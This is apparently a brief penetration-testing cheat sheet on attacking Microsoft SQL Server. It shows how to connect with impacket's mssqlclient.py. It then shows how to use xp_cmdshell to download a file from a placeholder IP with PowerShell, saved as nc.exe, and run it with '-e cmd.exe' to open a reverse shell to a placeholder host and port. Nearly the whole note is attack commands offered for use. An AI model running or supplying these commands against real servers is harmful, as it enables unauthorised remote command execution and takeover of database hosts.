# MSSQL

## mssqlclient.py

- From impacket

```
mssqlclient.py user@server -db dbname -windows-auth
```

## Get Reverse Shell (Need XP_CMDSHELL)

```
SQL> EXEC xp_cmdshell 'powershell.exe Invoke-WebRequest -o nc.exe http://xx.xx.xx.xx/file.exe'
SQL > EXEC xp_cmdshell 'file.exe -e cmd.exe xxx.xxx.xxx.xxx xxxx'
```

